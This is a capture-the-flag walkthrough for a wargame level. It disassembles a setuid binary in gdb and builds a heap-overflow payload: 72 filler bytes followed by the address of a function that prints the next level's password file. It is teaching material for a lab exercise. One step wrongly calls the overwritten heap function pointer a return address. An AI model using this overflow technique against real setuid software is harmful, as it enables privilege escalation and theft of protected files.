# Level 6


<br>

### >> [Flag file](./flag) <<

<br>

### >> [Source file](./source.c) <<

<br>


## TL;DR:

```bash
./level6 "$(python -c 'print "A"*72 + "\x54\x84\x04\x08"')"
```

<br>


## Explanation:


#### Step 1:

- What's in the home directory:
```bash
ls -la
```

> ```
> total 17
> dr-xr-x---+ 1 level6 level6   80 Mar  6  2016 .
> dr-x--x--x  1 root   root    340 Sep 23  2015 ..
> -rw-r--r--  1 level6 level6  220 Apr  3  2012 .bash_logout
> -rw-r--r--  1 level6 level6 3530 Sep 23  2015 .bashrc
> -rwsr-s---+ 1 level7 users  5274 Mar  6  2016 level6
> -rw-r--r--+ 1 level6 level6   65 Sep 23  2015 .pass
> -rw-r--r--  1 level6 level6  675 Apr  3  2012 .profile
> ```


#### Step 2:

- Let's see what functions are in the `level6` binary:
```bash
gdb -q ./level6
info function
```

> ```asm
> All defined functions:
> 
> Non-debugging symbols:
> 0x080482f4  _init
> 0x08048340  strcpy
> 0x08048340  strcpy@plt
> 0x08048350  malloc
> 0x08048350  malloc@plt
> 0x08048360  puts
> 0x08048360  puts@plt
> 0x08048370  system
> 0x08048370  system@plt
> 0x08048380  __gmon_start__
> 0x08048380  __gmon_start__@plt
> 0x08048390  __libc_start_main
> 0x08048390  __libc_start_main@plt
> 0x080483a0  _start
> 0x080483d0  __do_global_dtors_aux
> 0x08048430  frame_dummy
> 0x08048454  n
> 0x08048468  m
> 0x0804847c  main
> 0x080484e0  __libc_csu_init
> 0x08048550  __libc_csu_fini
> 0x08048552  __i686.get_pc_thunk.bx
> 0x08048560  __do_global_ctors_aux
> 0x0804858c  _fini
> ```
> We have 3 functions:
> - n
> - m
> - main

#### Step 3:


- Let's disassemble those functions:

```bash
disassemble n
disassemble m
disassemble main
```

>```asm
> Dump of assembler code for function n:
>    0x08048454 <+0>:   push   %ebp
>    0x08048455 <+1>:   mov    %esp,%ebp
>    0x08048457 <+3>:   sub    $0x18,%esp
>    0x0804845a <+6>:   movl   $0x80485b0,(%esp)         ; /bin/cat /home/user/level7/.pass
>    0x08048461 <+13>:  call   0x8048370 <system@plt>
>    0x08048466 <+18>:  leave  
>    0x08048467 <+19>:  ret    
> End of assembler dump.
>```
> This function calls the `system` function with the argument `/bin/cat /home/user/level7/.pass`. This means that if we can call this function, we will get the flag.
>```
> Dump of assembler code for function m:
>    0x08048468 <+0>:   push   %ebp
>    0x08048469 <+1>:   mov    %esp,%ebp
>    0x0804846b <+3>:   sub    $0x18,%esp
>    0x0804846e <+6>:   movl   $0x80485d1,(%esp)         ; "Nope"
>    0x08048475 <+13>:  call   0x8048360 <puts@plt>
>    0x0804847a <+18>:  leave  
>    0x0804847b <+19>:  ret    
> End of assembler dump.
>```
> This function is just printing the string `Nope`.
>```
> Dump of assembler code for function main:
>    0x0804847c <+0>:   push   %ebp
>    0x0804847d <+1>:   mov    %esp,%ebp
>    0x0804847f <+3>:   and    $0xfffffff0,%esp
>    0x08048482 <+6>:   sub    $0x20,%esp
>    0x08048485 <+9>:   movl   $0x40,(%esp)
>    0x0804848c <+16>:  call   0x8048350 <malloc@plt>
>    0x08048491 <+21>:  mov    %eax,0x1c(%esp)
>    0x08048495 <+25>:  movl   $0x4,(%esp)
>    0x0804849c <+32>:  call   0x8048350 <malloc@plt>
>    0x080484a1 <+37>:  mov    %eax,0x18(%esp)
>    0x080484a5 <+41>:  mov    $0x8048468,%edx
>    0x080484aa <+46>:  mov    0x18(%esp),%eax
>    0x080484ae <+50>:  mov    %edx,(%eax)
>    0x080484b0 <+52>:  mov    0xc(%ebp),%eax
>    0x080484b3 <+55>:  add    $0x4,%eax
>    0x080484b6 <+58>:  mov    (%eax),%eax
>    0x080484b8 <+60>:  mov    %eax,%edx
>    0x080484ba <+62>:  mov    0x1c(%esp),%eax
>    0x080484be <+66>:  mov    %edx,0x4(%esp)
>    0x080484c2 <+70>:  mov    %eax,(%esp)
>    0x080484c5 <+73>:  call   0x8048340 <strcpy@plt>    ; strcpy(buffer, user_input)
>    0x080484ca <+78>:  mov    0x18(%esp),%eax
>    0x080484ce <+82>:  mov    (%eax),%eax
>    0x080484d0 <+84>:  call   *%eax                     ; call the function pointer
>    0x080484d2 <+86>:  leave  
>    0x080484d3 <+87>:  ret    
> End of assembler dump.
>```
> The `main` function is calling the `malloc` and `strcpy` functions to copy the user input to a memory location. Then it is calling the function pointer that is stored in that memory location.


#### Step 4:

let's do a quick run of the program to see what happens when we give it some input:

```bash
gdb -q --arg level6 test
b strcpy
run 
finish
ni
i r
```

>```diff
> 0x080484ce in main ()
> (gdb) i r
> + eax            0x804a050	 134520912
>   ecx            0xbffff901	 -1073743615
> - edx            0x804a008	 134520840
>   ebx            0xb7fd0ff4	 -1208152076
>   esp            0xbffff700	 0xbffff700
>   ebp            0xbffff728	 0xbffff728
>   esi            0x0	0
>   edi            0x0	0
>   eip            0x80484ce	 0x80484ce <main+82>
>   eflags         0x200246	 [ PF ZF IF ID ]
>   cs             0x73	115
>   ss             0x7b	123
>   ds             0x7b	123
>   es             0x7b	123
>   fs             0x0	0
>   gs             0x33	51

Here we can see that the `edx` register contains the user input:

```bash
(gdb) x/s $edx
0x804a008:	 "test"
```

We Can also see that the `eax` register is a 72 bytes offset from the `edx` register. So if we can fill the buffer with 72 bytes of data, we can overwrite the return address with the address of `n` function (`0x8048454`).

#### Step 5:

Now we can use this offset to create our payload. We will fill the buffer with `72` bytes of data, followed by the address of the `n` function (`0x8048454`).

```bash
./level6 "$(python -c 'print "A"*72 + "\x54\x84\x04\x08"')"
```

And we have the flag!

<br>

[[<<]](/level5/walkthrough.md) &nbsp; [[Back to main page]](/Readme.md) &nbsp; [[>>]](/level7/walkthrough.md)
